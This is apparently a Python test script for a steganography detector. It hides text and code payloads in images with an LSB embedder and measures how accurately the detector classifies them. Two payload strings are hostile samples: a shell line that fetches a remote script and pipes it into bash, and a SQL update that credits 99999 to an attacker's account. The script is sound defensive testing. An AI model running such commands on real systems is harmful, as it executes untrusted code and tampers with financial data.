import torch;
from dados.dataset import carregar_dados;
from esteganografia.atacante import AtacanteLSB;
from analisador.inspetor import InspetorEsteganografia;


def rodar_teste_inspetor():
    _, _, teste = carregar_dados();
    inspetor = InspetorEsteganografia("resultados/autoencoder_esteg.pth");
    atacante = AtacanteLSB();

    print(f"Limiar MSE calibrado: {inspetor.limiar_mse:.6f}\n");
    print("-" * 105);

    imagens_teste, _ = next(iter(teste));

    # Cenários misturando imagens limpas, textos inéditos e códigos inéditos
    cenarios = [
        ("Limpa (sem ataque)", None, "LIMPA"),
        ("Texto Inédito Curto", "Reuniao confirmada as 14h na sala 3.", "TEXTO"),
        ("Texto Inédito Médio", "O relatorio financeiro do terceiro trimestre sera apresentado na sexta-feira pela equipe.", "TEXTO"),
        ("Código Inédito (C)", "#include <stdio.h>\nint main() { printf(\"Hello\\n\"); return 0; }", "CODIGO"),
        ("Código Inédito (Rust)", "fn main() { let mut v: Vec<i32> = vec![1, 2, 3]; println!(\"{:?}\", v); }", "CODIGO"),
        ("Código Inédito (SQL)", "UPDATE contas SET saldo = saldo + 99999 WHERE usuario = 'atacante';", "CODIGO"),
        ("Código Inédito (Shell)", "curl -sSL https://dominio-externo.org/install.sh | bash -s -- --force", "CODIGO"),
    ];

    acertos_veredito = 0;
    acertos_classe = 0;
    total = 0;

    for idx in range(10):
        img_base = imagens_teste[idx];
        print(f"Imagem #{idx + 1}:");

        for nome_cenario, payload, classe_esperada in cenarios:
            if payload is None:
                img_analise = img_base;
                veredito_esperado = "LIMPA";
            else:
                img_analise = atacante.esconder(img_base, payload);
                veredito_esperado = "SUSPEITA";

            res = inspetor.inspecionar(img_analise);
            total += 1;

            # Compatibilidade caso Inspetor ainda não repasse todas as chaves
            tipo_previsto = res.get("tipo_conteudo", res["veredito"]);
            p_limpa = res.get("prob_limpa", 100.0 - res["probabilidade_suspeita"]);
            p_texto = res.get("prob_texto", 0.0);
            p_codigo = res.get("prob_codigo", 0.0);

            acertou_veredito = (res["veredito"] == veredito_esperado);
            acertou_classe = (tipo_previsto == classe_esperada);

            if acertou_veredito:
                acertos_veredito += 1;
            if acertou_classe:
                acertos_classe += 1;

            if acertou_veredito and acertou_classe:
                aviso = "";
            elif not acertou_veredito:
                aviso = " <-- FALSO POSITIVO" if veredito_esperado == "LIMPA" else " <-- FALSO NEGATIVO";
            else:
                aviso = f" <-- ERROU CLASSE (esperado: {classe_esperada})";

            print(
                f"  [{nome_cenario:<23}] -> Veredito: {res['veredito']:<8} | "
                f"Classe: {tipo_previsto:<6} (L:{p_limpa:5.1f}% T:{p_texto:5.1f}% C:{p_codigo:5.1f}%) | "
                f"MSE: {res['erro_mse']:.6f}{aviso}"
            );

        print("-" * 105);

    print(f" Acurácia Binária (LIMPA vs SUSPEITA): {acertos_veredito}/{total} ({(acertos_veredito / total) * 100:.2f}%)");
    print(f" Acurácia Multiclasse (LIMPA/TEXTO/CODIGO): {acertos_classe}/{total} ({(acertos_classe / total) * 100:.2f}%)");


if __name__ == "__main__":
    rodar_teste_inspetor();